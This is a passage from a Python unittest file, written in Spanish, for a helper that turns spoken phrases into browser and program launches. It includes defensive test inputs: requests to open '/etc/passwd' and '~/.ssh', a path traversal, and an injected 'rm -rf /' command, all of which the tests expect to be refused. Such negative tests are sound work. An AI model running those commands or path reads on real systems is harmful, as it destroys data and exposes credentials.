        self.assertEqual(self.args(), [["xdg-open", "https://www.youtube.com/results?search_query=gatos"]])
        self.assertEqual(r["que"], "buscar")

    def test_buscar_sin_donde_es_google(self):
        pc.hacer({"que": "buscar", "valor": "gatos"})
        self.assertIn("google.com/search", self.args()[0][1])

    def test_buscar_con_idioma(self):
        pc.hacer({"que": "buscar", "valor": "", "donde": "noticias", "navegador": ""}, "ca")
        self.assertIn("hl=ca", self.args()[0][1])
        pc.hacer({"que": "buscar", "valor": "Linux", "donde": "wikipedia", "navegador": ""}, "en")
        self.assertIn("//en.wikipedia.org", self.args()[1][1])
        pc.hacer({"que": "buscar", "valor": "Linux", "donde": "wikipedia", "navegador": ""}, "zz")
        self.assertIn("//es.wikipedia.org", self.args()[2][1])

    def test_programa(self):
        e = self.desktop("Terminal", _id="org.gnome.Terminal")
        r = pc.hacer({"que": "programa", "valor": "terminal", "donde": "", "navegador": ""})
        self.assertEqual(self.args(), [["gio", "launch", str(e)]])
        self.assertTrue(r["ok"])

    def test_ruta(self):
        (self.casa / "Descargas").mkdir()
        r = pc.hacer({"que": "ruta", "valor": "descargas"})
        self.assertEqual(self.args(), [["xdg-open", str((self.casa / "Descargas").resolve())]])
        self.assertTrue(r["ok"])

    def test_ruta_prohibida(self):
        r = pc.hacer({"que": "ruta", "valor": "/etc/passwd"})
        self.assertEqual(r["estado"], "no_permitido")
        self.nada()

    def test_pedido_mal_formado(self):
        for p in (None, [], "web", 5, {}, {"que": "borrar", "valor": "x"}, {"que": "web", "valor": 5},
                  {"que": 5, "valor": "x"}, {"que": "web", "valor": "x", "navegador": 5},
                  {"que": "buscar", "valor": "x", "donde": ["google"]}, {"valor": "example.com"}):
            r = pc.hacer(p)
            self.forma(r)
            self.assertEqual(r["estado"], "error", p)
        self.nada()

    def test_pedido_con_claves_de_mas(self):
        r = pc.hacer({"que": "web", "valor": "example.com", "exec": "rm -rf /", "args": ["--mala"]})
        self.assertEqual(self.args(), [["xdg-open", "https://example.com"]])
        self.assertTrue(r["ok"])

    def test_de_la_frase_a_la_accion(self):
        r = pc.hacer(pc.entender("abre Chrome y busca las noticias de hoy"))
        self.assertEqual(self.args(), [["google-chrome", "https://news.google.com/?hl=es&gl=ES&ceid=ES:es"]])
        self.assertEqual(r["texto"], "He pedido a tu ordenador que abra Chrome con las noticias de hoy "
                                     "(no puedo ver tu pantalla para comprobarlo).")

    def test_de_la_frase_a_la_accion_en_catalan(self):
        pc.hacer(pc.entender("obre el Firefox i cerca el temps a Girona"), "ca")
        self.assertEqual(self.args(), [["firefox", "https://www.google.com/search?q=el+temps+a+Girona"]])

    def test_lo_que_entiende_nunca_deja_abrir_una_ruta_ajena(self):
        for f in ("abre /etc/passwd", "abre ~/.ssh", "abre la carpeta /usr/bin", "abre el documento ../otra/a.pdf"):
            p = pc.entender(f)
            if p is not None:
                self.assertFalse(pc.hacer(p)["ok"], f)
        self.nada()


if __name__ == "__main__":
    unittest.main()
